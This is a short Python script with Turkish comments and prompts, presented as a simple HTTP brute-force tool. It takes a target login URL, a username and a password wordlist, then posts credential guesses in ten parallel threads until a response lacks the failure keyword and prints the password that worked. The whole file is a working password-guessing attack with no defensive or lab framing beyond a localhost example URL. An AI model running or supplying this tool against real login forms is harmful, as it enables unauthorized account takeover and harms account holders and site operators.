import concurrent.futures
import sys
import requests

def test_credential(url, username, password, failure_keyword):
    # Hedef formun input isimleri farklıysa 'username' ve 'password' kısımlarını düzenle.
    payload = {'username': username, 'password': password}
    try:
        response = requests.post(url, data=payload, timeout=5)
        if response.status_code == 200 and failure_keyword not in response.text:
            return password
    except requests.RequestException:
        pass
    return None

def main():
    print("--- Basit HTTP Brute Force Aracı ---")
    url = input("Hedef URL (örn: http://localhost/login): ").strip()
    username = input("Hedef Kullanıcı Adı: ").strip()
    wordlist_path = input("Wordlist Dosya Yolu (örn: wordlist.txt): ").strip()
    failure_keyword = input("Hatalı Giriş Yanıtındaki Metin (örn: Invalid): ").strip()

    try:
        with open(wordlist_path, 'r', encoding='utf-8', errors='ignore') as f:
            passwords = [line.strip() for line in f if line.strip()]
    except FileNotFoundError:
        print(f"\n[!] Hata: '{wordlist_path}' dosyası bulunamadı.")
        sys.exit(1)

    print(f"\n[i] Toplam {len(passwords)} şifre yüklendi. Denemeler başlıyor...\n")

    found = False
    with concurrent.futures.ThreadPoolExecutor(max_workers=10) as executor:
        futures = {executor.submit(test_credential, url, username, pwd, failure_keyword): pwd for pwd in passwords}
        
        for future in concurrent.futures.as_completed(futures):
            pwd = futures[future]
            try:
                result = future.result()
                if result:
                    print(f"\n[+] BAŞARILI! Doğru Şifre: {result}")
                    found = True
                    executor.shutdown(wait=False, cancel_futures=True)
                    break
                else:
                    print(f"[-] Deneniyor: {pwd}", end='\r')
            except Exception:
                pass

    if not found:
        print("\n\n[-] İşlem tamamlandı. Doğru şifre listede bulunamadı.")

if __name__ == "__main__":
    main()

